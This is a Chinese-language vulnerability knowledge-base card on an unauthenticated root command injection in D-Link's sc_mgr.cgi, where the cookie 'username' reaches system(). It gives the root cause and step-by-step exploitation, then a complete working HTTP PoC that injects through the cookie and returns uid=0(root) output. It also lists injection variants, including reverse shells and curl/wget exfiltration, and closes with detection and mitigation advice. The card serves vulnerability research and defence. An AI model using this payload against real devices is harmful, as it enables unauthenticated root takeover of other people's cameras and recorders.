---
id: iot-dlink-sc-mgr-cgi-cookie-username-command-injection
title: D-Link sc_mgr.cgi 未授权命令注入：sub_8D14 把 cookie username 拼进 echo 命令交给 system，单引号闭合 + & 注入并回显
type: scenario
domain: iot
path: iot
technique: dlink-scmgr-sub8d14-cookie-username-echo-system-command-injection
tags:
- iot
- dlink
- firmware
- cgi
- command-injection
- cookie
- root
- lighttpd
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T17:52:18+08:00'
  notes: 已对照原文与13张图片核对：sub_8D14回环判定、cookie username拼入echo+system、cmd分支与404控制流、真实HTTP响应uid=0(root)均一致；按截图修正PoC为无空格cookie值并删除响应体中不存在的groups字段；lighttpd由响应Server头证实；原文未标注型号/固件版本故affected_versions留空
url: /docs/iot/iot-dlink-sc-mgr-cgi-cookie-username-command-injection/
draft: false
kb_aliases:
- sc_mgr.cgi 命令注入
- D-Link sc_mgr RCE
- cgiCookieString username 注入
- sub_8D14 命令注入
- echo username 注入
- D-Link 摄像头 CGI 命令执行
---

# 一句话结论

D-Link 设备的 `sc_mgr.cgi` 在 `sub_8D14` 中检测到客户端不是 127.0.0.1 时，用 `cgiCookieString("username", ...)` 取出 cookie 中的 `username`，`sprintf` 拼成 `echo '<username>' '<客户端IP>'>/tmp/test` 后直接 `system()` 执行；cookie 值里的单引号可闭合命令、`&` 可串联任意命令，且 CGI 以 root 运行、system 的输出直接进入 HTTP 响应体，因此未认证的远程请求即可注入并回显 root 命令（如 `id`）。

# 原理

- **入口与调用关系**：`cgiMain` 首先调用 `sub_8D14()` 做“来源检查”；`sub_8D14` 里若 `cgiRemoteAddr`（客户端地址）等于 `127.0.0.1` 就直接返回 1，否则进入 else 分支执行下述逻辑。这意味着正常远程访问者（非回环地址）必然进入漏洞分支。
- **注入点**：else 分支先 `cgiCookieString("username", &v2, 1024)` 读取 cookie，再：
  - `sprintf(&v3, "echo '%s' '%s'>/tmp/test", &v2, cgiRemoteAddr);`
  - `system(&v3);`
  第二条 `%s` 是客户端 IP，攻击者难以控制成 shell 元字符；第一条 `%s` 完全来自 cookie `username`，没有任何转义/过滤。
- **逃逸方式**：模板用单引号包裹用户名，cookie 值形如 `mqweewq' & id & echo '` 时，拼出的命令变为 `echo 'mqweewq' & id & echo '' '<ip>'>/tmp/test`——`&` 把 `id` 作为独立命令串行执行；多余的补位引号由后面的 `echo '` 吃掉，保证命令语法完整。
- **为什么能回显**：CGI 由 lighttpd 启动，`system()` 子进程继承 CGI 的 stdout，命令输出随 HTTP 响应体返回；同时 `sub_8D14` 返回 `sub_9020` 的结果，若不为 1，`cgiMain` 会走 `cgiHeaderStatus(404, "not found")`，因此响应里常同时出现命令输出和 `Status: 404 not found`——404 只是控制流结果，不影响注入命令已执行。
- **与 cmd 参数的关系**：`cgiMain` 在 `sub_8D14()==1` 时才读取表单参数 `cmd` 并分发 `SC_Get_Info`/`SC_Start`/`SC_Stop`；RCE 发生在 `sub_8D14` 内部、早于该判断，所以 `cmd` 传任意值都能触发（原文实测 `SC_Get_Info` 与 `SC_Start` 均回显）。
- **权限与暴露面**：request 中无任何认证头，仅一个 `Cookie: username=...`，说明该 CGI 路径可直接匿名访问；设备 CGI 通常以 root 运行，实测回显 `uid=0(root)`，危害为未认证 root RCE。

# 触发条件

- 攻击者可访问设备 Web 管理面的 `/cgi-bin/sc_mgr.cgi`。
- 请求来源地址不是 127.0.0.1（正常远程访问即满足；来自设备本机回环时漏洞分支被跳过）。
- 设备固件中的 `sc_mgr.cgi` 使用上述 `sub_8D14` 实现（D-Link 部分摄像头/NVR 等设备；原文未标注具体型号与固件版本）。
- Cookie 值可包含单引号与 `&`（HTTP 客户端可控），且设备未对 cookie 做过滤。

# 利用步骤

1. 确认目标存在 `/cgi-bin/sc_mgr.cgi`（可直接请求，无需认证）。
2. 构造请求：`cmd` 任取 `SC_Get_Info`/`SC_Start`/`SC_Stop` 或任意值，Cookie 中写入闭合单引号并串联命令的 payload，例如 `username=mqweewq' & id & echo '`。
3. 发送请求后读取响应体：`echo 'mqweewq'`、`id` 的输出会与 `Status: 404 not found` 一同返回，`uid=0(root)` 即确认 root 命令执行。
4. 按需替换 `id` 为任意命令（读取配置、写文件、反弹 shell 等）；长命令可用 base64 或多次请求拼接。

# PoC

原文复现请求（凭据/主机为原文占位）：

```http
GET /cgi-bin/sc_mgr.cgi?cmd=SC_Get_Info HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0
Accept: */*
Connection: close
Cookie: username=mqweewq'&id&echo';
```

响应体（原文截图）包含：

```text
mqweewq
uid=0(root) gid=0(root)
Status: 404 not found
```

`cmd=SC_Start` 时同样回显 `uid=0(root)`，说明注入与 `cmd` 取值无关。注入对应的后端代码结构：

```c
cgiCookieString("username", &v2, 1024);
sprintf(&v3, "echo '%s' '%s'>/tmp/test", &v2, cgiRemoteAddr);
system(&v3);
```

# 变体与关联

- 同一设备/同族 CGI 的其他注入点：路径参数、表单参数、ping/traceroute 目标等；库内已有 D-Link DI-8100 `msp_info.htm`、DIR-615/645/815 `service.cgi`、DIR-820L ping/device_name、DIR-823G HNAP、DIR-816 日期等命令注入卡，可对照“参数→sprintf→system”的同一模式，但本卡入口为 `sc_mgr.cgi` 的 cookie `username`，与上述均不同。
- 注入语法可换成反引号、`;`、管道、`$()` 等，只要闭合单引号即可；命令回显依赖 CGI stdout 继承，若被重定向可用外带（curl/wget）或写文件到 Web 目录。
- 该漏洞点位于 `sub_8D14` 的“来源检查”逻辑内，属于安全检查函数自身引入注入的典型；同模式常见于把客户端 IP、用户名、UA 等写入临时日志/文件的 `system("echo ...")` 调用。
- 边界：来源为 127.0.0.1 时漏洞分支不执行；若厂商过滤 cookie 单引号或改成 `execve` 参数数组，链失效。

# 检测与防御

- 检测：`/cgi-bin/sc_mgr.cgi` 请求的 `Cookie: username` 中含单引号、`&`、`;`、反引号、`$(` 等 shell 元字符；响应体出现 `Status: 404 not found` 与命令输出混杂；CGI 进程（httpd/lighttpd 拉起的 `sc_mgr.cgi`）异常派生 `/bin/sh`/`id` 等子进程。
- 防御：升级/替换受影响固件；若无法升级，限制管理面仅内网/白名单访问，禁止该 CGI 对公网开放；对 cookie 与所有拼入 shell 的参数做严格白名单校验并改用参数化 `execve`；CGI 降权运行；WAF 拦截 cookie/参数中的 shell 元字符。
